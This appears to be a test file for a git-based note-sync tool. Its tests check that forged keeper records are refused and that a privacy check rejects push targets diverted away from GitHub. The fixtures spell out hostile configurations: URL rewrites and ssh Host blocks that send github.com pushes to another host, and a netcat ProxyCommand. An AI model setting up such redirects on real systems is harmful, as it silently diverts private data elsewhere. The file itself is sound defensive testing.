    const forged = JSON.stringify({ holds: [{ path: "notes/a.md", rule: "held" }], quarantined: [{ path: "notes/a.md", rule: "scanner" }] });
    pushRecord(r, { "notes/a.md": ["100644", "a\nslipped in under a forged exemption\n"], [STATUS_JSON]: ["100644", forged] },
      `keeper\n\nApplied-Mac-Seq: 1\nApplied-Mac-Commit: ${outbox}\nQuarantined: notes/a.md scanner\n`);
    const state = () => ({ head: head(r), index: indexHash(r), tree: treeHash(r.mac, ["MEMORY/OBSERVABILITY", "MEMORY/HUB"]) });
    const before = state();
    for (let i = 0; i < 2; i++) {
      r.advance();
      const t = await tick(r.w, { shadow: false });
      expect(t.forward ?? "").not.toContain("main moved forward");
      expect(state()).toEqual(before);
    }
    expect(r.read("notes/a.md")).not.toContain("forged");
    expect(r.events.filter((e) => e.key === "forward-refused")).toHaveLength(1);
  }, T);

  test("M4: the forward check anchors on the batch the Mac recorded: a mailbox someone else rewrote moves nothing and raises one fixed alert", async () => {
    const r = rig();
    r.write("notes/b.md", "b\n");
    expect((await tick(r.w, { shadow: false })).result).toBe("shipped batch 1");
    expect((await keeperTick(r.k)).result).toBe("applied batch 1");
    r.advance();
    expect((await tick(r.w, { shadow: false })).forward).toContain("main moved forward");
    const state = () => ({ head: head(r), index: indexHash(r), tree: treeHash(r.mac, ["MEMORY/OBSERVABILITY", "MEMORY/HUB"]) });
    const before = state();
    sh(r.mac, ["fetch", "-q", "origin"]);
    const forgedBatch = plumbCommit(r.mac, sh(r.mac, ["rev-parse", "refs/remotes/origin/main"]), { "notes/a.md": ["100644", "a\nforged batch\n"] }, "mac batch 1\n\nMac-Seq: 1\n");
    sh(r.mac, ["push", "-q", "origin", `+${forgedBatch}:refs/heads/mac-outbox`]);
    pushRecord(r, { "notes/a.md": ["100644", "a\nforged batch\n"] }, `keeper\n\nApplied-Mac-Seq: 1\nApplied-Mac-Commit: ${forgedBatch}\n`);
    for (let i = 0; i < 2; i++) {
      r.advance();
      const t = await tick(r.w, { shadow: false });
      expect(t.forward ?? "").not.toContain("main moved forward");
      expect(state()).toEqual(before);
    }
    const ev = r.events.filter((e) => e.key === "outbox-mismatch");
    expect(ev).toHaveLength(1);
    expect(ev[0].title).toBe("the mailbox no longer holds the batch the Mac shipped: HEAD, the index and the tree were left alone");
  }, T);

  test("M2: refusals reaching the tick result, the log and the alert are bounded; the total is given", async () => {
    const r = rig();
    pushRecord(r, Object.fromEntries(Array.from({ length: 30 }, (_, i) => [`MEMORY/HUB/x${i}.exe`, ["100644", "{}\n"] as [string, string]])));
    r.advance();
    const t = await tick(r.w, { shadow: false });
    expect(t.hub?.refused).toBe(30);
    expect(t.hub?.skipped).toHaveLength(W.HUB_SKIPS_SHOWN);
    const ev = r.events.filter((e) => e.key === "hub-refused");
    expect(ev).toHaveLength(1);
    expect(ev[0].summary).toMatch(/^30 path\(s\): .*; and 20 more$/);
  }, T);

  test("M4: the forward check reads a bounded number of paths on the tick's clock, and trusts only HEAD and the last record that passed", () => {
    const r = rig();
    const o = { cwd: r.mac };
    const files = Object.fromEntries([1, 2, 3].map((i) => [`notes/q${i}.md`, ["100644", `q${i} from the record\n`] as [string, string]]));
    const rec = plumbCommit(r.mac, "HEAD", files, `keeper\n\n${[1, 2, 3].map((i) => `Quarantined: notes/q${i}.md scanner`).join("\n")}\n`);
    const applied = { at: rec, commit: null, seq: 0, seqValid: false };
    let ticks = 0;
    const due = () => { ticks++; };
    // Exempted by the record's own trailer and present nowhere the Mac trusts: foreign.
    expect(W.forwardCheck(r.w, loadState(r.w), rec, applied, o, due).kind).toBe("foreign");
    // The same content in the last record that passed: trusted.
    expect(W.forwardCheck(r.w, { ...loadState(r.w), trustedRec: rec }, rec, applied, o, due).kind).toBe("ok");
    expect(ticks).toBeGreaterThan(0);
    // More paths than the cap: foreign, whatever they hold.
    const capped = W.forwardCheck({ ...r.w, forwardMax: 2 } as WindowConfig, { ...loadState(r.w), trustedRec: rec }, rec, applied, o, due);
    expect(capped).toEqual({ kind: "foreign", count: 3, ids: "more than 2 paths to check" });
  }, T);

  test("M4: after a refusal nothing is built on the forged record, so a forged record acknowledging the newest batch is still refused", async () => {
    const r = rig();
    r.write("notes/b.md", "b\n");
    expect((await tick(r.w, { shadow: false })).result).toBe("shipped batch 1");
    expect((await keeperTick(r.k)).result).toBe("applied batch 1");
    r.advance();
    expect((await tick(r.w, { shadow: false })).forward).toContain("main moved forward");
    const forged = JSON.stringify({ holds: [{ path: "notes/a.md", rule: "held" }], quarantined: [] });
    const forge = () => {
      const outbox = r.ref("refs/heads/mac-outbox")!;
      const seq = /Mac-Seq: (\d+)/.exec(trailers(r.gh, outbox))?.[1] ?? "1";
      pushRecord(r, { "notes/a.md": ["100644", "a\nforged\n"], [STATUS_JSON]: ["100644", forged] },
        `keeper\n\nApplied-Mac-Seq: ${seq}\nApplied-Mac-Commit: ${outbox}\nQuarantined: notes/a.md scanner\n`);
    };
    forge();
    const before = head(r);
    const outbox1 = r.ref("refs/heads/mac-outbox");
    r.write("notes/b.md", "b\nmore from the Mac\n");
    r.advance();
    const t1 = await tick(r.w, { shadow: false });
    expect(t1.result).toMatch(/^not shipped: the record carries Mac-owned changes/);
    expect(r.ref("refs/heads/mac-outbox")).toBe(outbox1);
    forge();
    for (let i = 0; i < 2; i++) {
      r.advance();
      const t = await tick(r.w, { shadow: false });
      expect(t.forward ?? "").not.toContain("main moved forward");
    }
    expect(head(r)).toBe(before);
    expect(r.read("notes/a.md")).not.toContain("forged");
  }, T);

  test("L3: a URL rewrite is read NUL-separated, so a rewrite whose key holds a space is still seen", async () => {
    const dir = mkdtempSync(join(tmpdir(), "w3-rw-"));
    const repo = join(dir, "repo");
    sh(dir, ["init", "-q", repo]);
    sh(repo, ["config", "url.https://git.example.org/ x.pushInsteadOf", "https://github.com/"]);
    const o = { cwd: repo, anon: async () => "private" as const, reach: () => true };
    expect(await W.windowPrivacy("https://github.com/owner-x/memory-x.git", o)).toBe("unknown");
    sh(repo, ["config", "--unset", "url.https://git.example.org/ x.pushInsteadOf"]);
    expect(await W.windowPrivacy("https://github.com/owner-x/memory-x.git", o)).toBe("private");
    sh(repo, ["config", "url.https://git.example.org/.insteadOf", "https://github.com/"]);
    expect(await W.windowPrivacy("https://github.com/owner-x/memory-x.git", o)).toBe("unknown");
    rmSync(dir, { recursive: true, force: true });
  }, T);

  test("L3: the private check confirms the push goes to GitHub: another host with the same owner/repo, an alias resolving elsewhere, or a rewritten URL is unknown", async () => {
    const dir = mkdtempSync(join(tmpdir(), "w3-ssh-"));
    const cfg = join(dir, "ssh_config");
    writeFileSync(cfg, "Host gh-alias-rw\n  HostName github.com\n  User git\nHost elsewhere\n  HostName git.example.org\n  User git\n");
    const env = { GIT_SSH_COMMAND: `ssh -F ${cfg}` };
    expect(W.sshHostname("gh-alias-rw", env)).toBe("github.com");
    expect(W.sshHostname("elsewhere", env)).toBe("git.example.org");
    const asked: string[] = [];
    const o = { cwd: dir, env, anon: async (slug: string) => { asked.push(slug); return "private" as const; }, reach: () => true };
    expect(await W.windowPrivacy("gitlab.com:owner-x/memory-x.git", o)).toBe("unknown");
    expect(await W.windowPrivacy("elsewhere:owner-x/memory-x.git", o)).toBe("unknown");
    expect(await W.windowPrivacy("git@elsewhere:owner-x/memory-x.git", o)).toBe("unknown");
    expect(asked).toEqual([]);
    expect(await W.windowPrivacy("gh-alias-rw:owner-x/memory-x.git", o)).toBe("private");
    expect(await W.windowPrivacy("git@github.com:owner-x/memory-x.git", o)).toBe("private");
    expect(await W.windowPrivacy("https://github.com/owner-x/memory-x.git", o)).toBe("private");
    expect(asked).toEqual(["owner-x/memory-x", "owner-x/memory-x", "owner-x/memory-x"]);
    // A URL git would rewrite before pushing is not trusted.
    const repo = join(dir, "repo");
    sh(dir, ["init", "-q", repo]);
    sh(repo, ["config", "url.https://git.example.org/.pushInsteadOf", "https://github.com/"]);
    expect(await W.windowPrivacy("https://github.com/owner-x/memory-x.git", { ...o, cwd: repo })).toBe("unknown");
    rmSync(dir, { recursive: true, force: true });
  }, T);

  test("L3: the literal github.com is resolved too, and core.sshCommand is honoured, as the shared check does", async () => {
    const dir = mkdtempSync(join(tmpdir(), "w3-lit-"));
    const repo = join(dir, "repo");
    sh(dir, ["init", "-q", repo]);
    const hijack = join(dir, "ssh_hijack");
    writeFileSync(hijack, "Host github.com\n  HostName git.example.org\n  User git\n");
    const o = { anon: async () => "private" as const, reach: () => true };
    // A Host block can send the literal name elsewhere: the ssh forms are refused, https is not affected.
    const env = { GIT_SSH_COMMAND: `ssh -F ${hijack}` };
    expect(await W.windowPrivacy("git@github.com:owner-x/memory-x.git", { ...o, cwd: repo, env })).toBe("unknown");
    expect(await W.windowPrivacy("ssh://git@github.com/owner-x/memory-x.git", { ...o, cwd: repo, env })).toBe("unknown");
    expect(await W.windowPrivacy("https://github.com/owner-x/memory-x.git", { ...o, cwd: repo, env })).toBe("private");
    // The same redirect set through core.sshCommand, which git uses when GIT_SSH_COMMAND is not set.
    sh(repo, ["config", "core.sshCommand", `ssh -F ${hijack}`]);
    const bare = { ...process.env } as Record<string, string>;
    delete bare.GIT_SSH_COMMAND;
    expect(W.sshHostname("github.com", undefined, repo)).toBe(process.env.GIT_SSH_COMMAND ? W.sshHostname("github.com", undefined, repo) : "git.example.org");
    if (!process.env.GIT_SSH_COMMAND) expect(await W.windowPrivacy("git@github.com:owner-x/memory-x.git", { ...o, cwd: repo })).toBe("unknown");
    // A rewrite rule with an empty value matches every URL, so it is a rewrite of this one too.
    const repo2 = join(dir, "repo2");
    sh(dir, ["init", "-q", repo2]);
    expect(await W.windowPrivacy("https://github.com/owner-x/memory-x.git", { ...o, cwd: repo2 })).toBe("private");
    sh(repo2, ["config", "url.https://git.example.org/.pushInsteadOf", ""]);
    expect(await W.windowPrivacy("https://github.com/owner-x/memory-x.git", { ...o, cwd: repo2 })).toBe("unknown");
    // An ssh command that cannot be split exactly is refused: the check never runs a different program than the push.
    expect(await W.windowPrivacy("git@github.com:owner-x/memory-x.git", { ...o, cwd: repo, env: { GIT_SSH_COMMAND: "ssh -o 'ProxyCommand nc %h %p'" } })).toBe("unknown");
    rmSync(dir, { recursive: true, force: true });
  }, T);

  test("L2: an unreadable or non-finite free-space reading, or an unusable floor, ships nothing", async () => {
    const r = rig();
    r.write("notes/a.md", "a\nno reading\n");
    for (const w of [{ ...r.w, freeBytes: () => Number.NaN }, { ...r.w, freeBytes: () => Number.POSITIVE_INFINITY }, { ...r.w, floorBytes: Number.NaN }]) {
      r.advance();
      expect((await tick(w, { shadow: false })).result).toStartWith("failed");
    }
    expect(r.ref("refs/heads/mac-outbox")).toBeNull();
    expect(Number.isFinite(W.freeBytesAt(join(r.root, "no-such-folder")))).toBe(false);
  }, T);

  test("L6: a tick past its deadline stops as failed, and a tick counts as failed until it finishes", async () => {
    const r = rig();
    r.write("notes/a.md", "a\nslow\n");
    const t = await tick(r.w, { shadow: false, deadlineMs: 0 } as Parameters<typeof tick>[1]);
    expect(t.result).toMatch(/^failed: .*deadline/);
    expect(r.ref("refs/heads/mac-outbox")).toBeNull();
    expect(loadState(r.w).failStreak).toBe(1);
    let during = -1;
    r.advance();
    const t2 = await tick({ ...r.w, freeBytes: () => { during = loadState(r.w).failStreak; return 100 * GIB; } }, { shadow: false });
    expect(t2.result).toBe("shipped batch 1");
    expect(during).toBe(2);
    expect(loadState(r.w).failStreak).toBe(0);
  }, T);

  test("L6: the status command reports the last good tick from a local stamp, stale after thirty minutes", async () => {
    const r = rig();
    expect(W.statusReport?.(r.w, r.clock.now).last_good_tick.stale).toBe(true);
    r.write("notes/a.md", "a\ngood\n");
    expect((await tick(r.w, { shadow: false })).result).toBe("shipped batch 1");
    expect(existsSync(join(r.w.stateDir, "last-good-tick"))).toBe(true);
    expect(W.statusReport(r.w, r.clock.now).last_good_tick).toMatchObject({ at: r.clock.now.toISOString(), stale: false });
    expect(W.statusReport(r.w, new Date(r.clock.now.getTime() + 31 * 60_000)).last_good_tick.stale).toBe(true);
  }, T);
});
